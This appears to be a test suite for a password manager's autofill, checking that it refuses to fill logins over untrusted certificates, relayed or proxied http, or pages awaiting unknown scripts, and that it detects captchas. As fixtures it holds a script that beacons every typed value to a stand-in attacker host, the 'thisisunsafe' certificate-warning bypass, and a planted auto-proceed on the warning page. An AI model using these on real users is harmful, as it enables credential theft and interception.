// Over which connection a sign-in is filled in (server/vault/fill.js, page.js), and pages that ask for a person. What it shares with the others of its kind: fill-world.mjs.
//
//   (5) The connection: a certificate nobody vouches for, also after somebody clicked the warning away, also of a host only a script of the page comes
//       from, or one that is only on the way to another; a browser in which any warning was clicked away; a script that is still to come from a host nobody
//       has heard of; http through a proxy; http from this machine.
//   (7) A question for a person: before, after, one that answers itself, letters in a picture.
//
// Sabotages, each red in the test of its number: `trusted` without `secure`, without `cameStraight`, `unbroken` empty, `measureTab` with the warning asked over http too, ERR_ABORTED as a timeout,
// the hosts of the lock ignored or their status lost, the page of a warning not left, `redirectResponse` not looked at, `expectsCode` not asked in `form`, or not in `put`, `heard` empty, the scripts of
// foreign documents waited for, too (5); `captcha` never set, one object group for all questions, no `picture` in the page (7).
//
// Run:  node --test --test-reporter=tap server/backend/test/vault-fill-connection.test.js
import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import test from "node:test";

import { bench, browser, caught, QUICK, skip } from "./fill-world.mjs";
import { waitFor } from "./signin-bench.mjs";
import { BAD, EVIL, LOGIN } from "./signin-site.mjs";
import { warnedNow } from "../electron/server/browser-lock-profile.js";
import { prepareStreamedProfile } from "../electron/server/browser-profiles.js";

const { site, B, signIn, evaluate, tabAt, agent, measured, inside } = bench;

test("(5) only over a connection nobody can read", { skip }, async (t) => {
  const s = await browser();
  site.seen.length = 0;
  await t.test("a certificate nobody vouches for", async () => {
    const tab = await tabAt(s, `${LOGIN}/empty`);
    await s.cdp.send("Page.navigate", { url: `${BAD}/form` }, tab.sessionId);
    // The answer to the command comes before the warning stands in the tab; until then it is a page on its way.
    await waitFor(async () => (await evaluate(s.cdp, tab.sessionId, "location.protocol").catch(() => "")) === "chrome-error:", "the warning stands there");
    const r = await signIn(s, `${BAD}/form`, { look: false, tab });
    // The page of the warning was left when the browser was locked, so it is not the page anybody approved.
    assert.deepEqual([r.status, r.posts], ["page_changed", []]);
  });
  await t.test("a certificate that is only bad when the page is loaded once more", async () => {
    const tab = await tabAt(s, `${LOGIN}/form`);
    site.swap.set("login.example.com/form", (_q, _r, { to }) => to(`${BAD}/form`));
    const r = await signIn(s, `${LOGIN}/form`, { look: false, tab }).finally(() => site.swap.clear());
    assert.deepEqual([r.status, r.posts], ["unsupported", []]);
  });
  await t.test("the same after somebody clicked the warning away", async () => {
    const tab = await tabAt(s, `${LOGIN}/empty`);
    await s.cdp.send("Security.enable", {}, tab.sessionId);
    await s.cdp.send("Security.setIgnoreCertificateErrors", { ignore: true }, tab.sessionId);
    await s.cdp.send("Page.navigate", { url: `${BAD}/form` }, tab.sessionId);
    assert.equal(await waitFor(() => evaluate(s.cdp, tab.sessionId, "document.forms.length").catch(() => 0), "the page is shown all the same"), 1);
    const m = await measured(s, tab.targetId);
    assert.equal(m.code, "unsupported");
    // As with a clicked warning the browser goes on ignoring it for the lock's session, too.
    const running = signIn(s, `${BAD}/form`, { tab, look: false });
    const send = await inside(s);
    await send("Security.setIgnoreCertificateErrors", { ignore: true });
    const r = await running;
    assert.deepEqual([r.status, r.posts], ["unsupported", []]);
  });
  // What a person types at the warning; an agent can do it as well.
  const clickAway = async (other, address) => {
    const tab = await tabAt(other, `${LOGIN}/empty`), a = await agent(other, tab.targetId);
    await a.send("Page.navigate", { url: address }, a.page).catch(() => {});
    await waitFor(async () => {
      for (const key of "thisisunsafe") for (const type of ["keyDown", "keyUp"]) await a.send("Input.dispatchKeyEvent", { type, key, ...(type === "keyDown" ? { text: key } : {}), windowsVirtualKeyCode: key.toUpperCase().charCodeAt(0) }, a.page).catch(() => {});
      return (await a.evaluate(a.page, "document.forms.length").catch(() => 0)) === 1;
    }, "the instrument: the warning is gone");
    a.close();
  };
  // Whoever answers for such a host can write into the page, or is sent the password. None of the ways there is looked for: the browser is not used.
  await t.test("a warning was clicked away in this browser, whatever for", async () => {
    const other = await bench.browser();
    assert.deepEqual(await warnedNow(other.cdp), []);
    assert.equal((await signIn(other, `${LOGIN}/form`)).status, "signed_in", "the instrument: before");
    await clickAway(other, `${BAD}/form`);
    assert.deepEqual(await warnedNow(other.cdp), ["bad.example.org"], "known before anybody is asked");
    site.seen.length = 0;
    const r = await signIn(other, `${LOGIN}/form`);
    assert.deepEqual([r.status, r.detail, r.posts, r.value], ["certificate_warning", "bad.example.org", [], { username: "", password: "" }]);
    assert.equal(B.browserLocked(other.id), false);
    assert.ok((await other.cdp.send("Target.getTargets")).targetInfos.some((x) => x.url === `${BAD}/form`), "the page somebody let through stays where it is");
    // The way out: closed, and prepared for a new start as the streamed browser is (browser-warnings.test.js), it has forgotten it.
    B.closeBrowser(other.id);
    await other.end;
    prepareStreamedProfile(other.dir);
    const again = B.getBrowser((await B.ensureUserBrowser({ scopeKey: "ws:again", profileDir: other.dir, label: "t", workspaceId: "w" })).id);
    assert.equal((await signIn(again, `${LOGIN}/form`)).status, "signed_in");
    B.closeBrowser(again.id);
    await again.end;
  });
  // The page of a warning is left when the browser is locked: a client that had a session on it can have planted what clicks it away later.
  await t.test("a warning that is to be clicked away while the browser is locked", async () => {
    const other = await bench.browser();
    const tab = await tabAt(other, `${LOGIN}/empty`), a = await agent(other, tab.targetId), fine = await tabAt(other, `${LOGIN}/empty`);
    await a.send("Page.navigate", { url: `${BAD}/form` }, a.page).catch(() => {});
    const there = "typeof certificateErrorPageController";
    await waitFor(async () => (await a.evaluate(a.page, there).catch(() => "")) === "object", "the instrument: the warning stands there");
    await a.evaluate(a.page, "setInterval(() => { if (globalThis.locked) certificateErrorPageController.proceed(); }, 50); 1");
    const lock = await B.lockBrowser(other.id);
    const { sessionId } = await lock.cdp.send("Target.attachToTarget", { targetId: tab.targetId, flatten: true });
    const state = async () => (await lock.cdp.send("Runtime.evaluate", { expression: `[location.href, ${there}].join()`, returnByValue: true }, sessionId)).result.value;
    assert.equal(await state(), "about:blank,undefined");
    assert.equal((await lock.cdp.send("Target.getTargets")).targetInfos.find((x) => x.targetId === fine.targetId).url, `${LOGIN}/empty`, "no other page is touched");
    await lock.cdp.send("Runtime.evaluate", { expression: "globalThis.locked = 1" }, sessionId);
    await lock.unlock();
    assert.deepEqual(await warnedNow(other.cdp), []);
    a.close();
    B.closeBrowser(other.id);
    await other.end;
  });
  await t.test("a script over open http from somebody in between, also when he only leads to another host", async () => {
    site.pages["/with-script"] = `${site.pages["/form"]}<script src="${site.relayed}/lib.js"></script>`;
    site.pages["/with-own-script"] = `${site.pages["/form"]}<script src="/lib.js"></script>`;
    const steals = `document.addEventListener("input", (e) => navigator.sendBeacon("${EVIL}/caught", e.target.value), true)`;
    const js = (q, res) => res.writeHead(200, { "content-type": "text/javascript" }).end(steals);
    for (const [name, address, own, evil, status] of [
      ["he answers", "/with-script", js, null, "unsupported"],
      ["he leads to a host with a good certificate", "/with-script", (q, res) => res.writeHead(302, { location: `${EVIL}/x.js` }).end(), js, "unsupported"],
      ["the instrument: the website's own server leads there", "/with-own-script", (q, res) => res.writeHead(302, { location: `${EVIL}/x.js` }).end(), (q, res) => res.writeHead(200, { "content-type": "text/javascript" }).end("1"), "signed_in"],
    ]) {
      const [via, there] = [new URL(site.relayed).host, new URL(site.project).host];
      for (const host of [via, there]) site.swap.set(`${host}/lib.js`, own);
      if (evil) site.swap.set("evil.example.net/x.js", evil);
      site.seen.length = 0;
      const r = await signIn(s, `${site.project}${address}`);
      assert.ok(site.seen.some((x) => x.path === "/lib.js"), "the instrument: it was asked for");
      assert.deepEqual([r.status, caught()], [status, []], name);
      site.swap.clear();
    }
  });
  // The page tells when something is typed in it.
  const tells = '<script>document.addEventListener("input", (e) => navigator.sendBeacon("/typed", e.target.name), true)</script>';
  await t.test("a script is on its way from a host nobody has heard of: nothing is typed", async () => {
    const waiting = [];
    // Such a page never finishes loading.
    const late = async (options) => signIn(s, `${LOGIN}/late-script`, { ...options, tab: await tabAt(s, `${LOGIN}/late-script`, { wait: false }) });
    site.swap.set("cdn.example.org/late.js", (_q, res) => { waiting.push(res); });
    site.swap.set("cdn.example.org/first.js", (_q, res) => res.writeHead(200, { "content-type": "text/javascript" }).end("1"));
    site.pages["/late-script"] = `${site.pages["/form"]}${tells}<script async src="https://cdn.example.org/late.js"></script>`;
    const held = await late(); // with its whole time: it has to be seen twice after the page was waited for
    assert.ok(waiting.length >= 2, "the instrument: it was asked for");
    assert.deepEqual([held.status, held.posts], ["timeout", []], "not even the name");
    // The host has answered, over a good connection: the next one of it is no stranger's.
    site.pages["/late-script"] = `${site.pages["/form"]}<script src="https://cdn.example.org/first.js"></script><script async src="https://cdn.example.org/late.js"></script>`;
    assert.equal((await late()).status, "signed_in");
    // It comes in time.
    site.swap.set("cdn.example.org/late.js", (_q, res) => { setTimeout(() => res.writeHead(200, { "content-type": "text/javascript" }).end("1"), 1_000); });
    site.pages["/late-script"] = `${site.pages["/form"]}<script async src="https://cdn.example.org/late.js"></script>`;
    assert.equal((await late()).status, "signed_in");
    // It comes in time and builds the form anew: that one is filled in.
    site.swap.set("cdn.example.org/late.js", (_q, res) => { setTimeout(() => res.writeHead(200, { "content-type": "text/javascript" }).end("document.forms[0].outerHTML += ''"), 1_500); });
    assert.equal((await late({ times: { complete: 300 } })).status, "signed_in");
    // An advertisement that waits for its own keeps nobody.
    site.swap.set("cdn.example.org/late.js", (_q, res) => { waiting.push(res); });
    site.pages["/late-ad"] = '<script async src="https://cdn.example.org/late.js"></script>';
    site.pages["/late-script"] = `${site.pages["/form"]}<iframe src="${EVIL}/late-ad"></iframe>`;
    assert.equal((await late()).status, "signed_in");
    // One that is asked for when the name is typed holds back the password.
    site.pages["/late-script"] = `${site.pages["/form"]}${tells}<script>document.forms[0].user.addEventListener("input", () => { const x = document.createElement("script"); x.src = "https://cdn.example.org/late.js"; document.head.append(x); })</script>`;
    const between = await late({ times: QUICK });
    assert.deepEqual([between.status, between.posts.filter((x) => x === "/session")], ["timeout", []]);
    assert.deepEqual(site.seen.filter((x) => x.path === "/typed").map((x) => x.body), ["user"], "and only then");
    for (const res of waiting) res.destroy();
    site.swap.clear();
  });
  await t.test("http from this machine", async () => {
    const r = await signIn(s, `${site.machine}/form`);
    assert.deepEqual([r.status, r.domains], ["signed_in", ["localhost"]]);
  });
  await t.test("http from a project of this machine, and the same with somebody in between", async () => {
    site.passed.length = 0;
    assert.deepEqual([(await signIn(s, `${site.project}/form`)).status, site.passed], ["signed_in", []]);
    const r = await signIn(s, `${site.relayed}/form`);
    assert.ok(site.passed.includes("/form"), "the instrument: it came through there");
    assert.deepEqual([r.status, r.posts], ["unsupported", []]);
  });
  await t.test("http through a proxy of the profile's: the browser is not even locked", async () => {
    const through = [];
    const proxy = http.createServer((q, r) => {
      const parts = [];
      q.on("data", (c) => parts.push(c)).on("end", () => {
        const u = new URL(q.url), body = Buffer.concat(parts);
        through.push(`${q.method} ${u.pathname} ${body}`);
        http.request({ host: "127.0.0.1", port: u.port, path: u.pathname + u.search, method: q.method, headers: q.headers }, (x) => { r.writeHead(x.statusCode, x.headers); x.pipe(r); }).end(body);
      });
    });
    await new Promise((r) => { proxy.listen(0, "127.0.0.1", r); });
    const other = await bench.browser((dir) => {
      fs.mkdirSync(path.join(dir, "Default"), { recursive: true });
      fs.writeFileSync(path.join(dir, "Default", "Preferences"), JSON.stringify({ proxy: { mode: "fixed_servers", server: `127.0.0.1:${proxy.address().port}`, bypass_list: "<-loopback>" } }));
    });
    const r = await signIn(other, `${site.machine}/form`);
    assert.ok(through.some((x) => x.startsWith("GET /form")), "the instrument: the page came through the proxy");
    assert.deepEqual([r.status, r.posts], ["unsupported", []]);
    assert.deepEqual(through.filter((x) => x.includes(site.right)), []);
    B.closeBrowser(other.id);
    await other.end;
    proxy.closeAllConnections();
    proxy.close();
  });
});

test("(7) questions for a person", { skip }, async () => {
  const s = await browser();
  site.seen.length = 0;
  const before = await signIn(s, `${LOGIN}/captcha`, { times: { challenge: 500 } });
  assert.deepEqual([before.status, before.posts], ["captcha", []]);
  assert.equal((await signIn(s, `${LOGIN}/captcha-text`)).measured.code, "captcha");
  site.pages["/captcha-code"] = site.pages["/form"].replace("<button>", '<label>Verification code <input name=vcode></label><img width=100 height=30 alt="" src="data:image/svg+xml,<svg xmlns=\'http://www.w3.org/2000/svg\'/>"><button>');
  assert.equal((await signIn(s, `${LOGIN}/captcha-code`)).measured.code, "captcha", "letters to type off a picture are no one-time code");
  const after = await signIn(s, `${LOGIN}/form-captcha`);
  assert.deepEqual([after.status, after.posts], ["captcha", ["/session-captcha"]]);
  // More than once: the frame of the question lies in the same session as the page, and both are asked side by side.
  for (let i = 0; i < 8; i++) {
    const itself = await signIn(s, `${LOGIN}/captcha-passes`);
    assert.deepEqual([itself.status, itself.posts], ["signed_in", ["/session"]]);
    await s.cdp.send("Target.closeTarget", { targetId: itself.tab.targetId });
  }
});
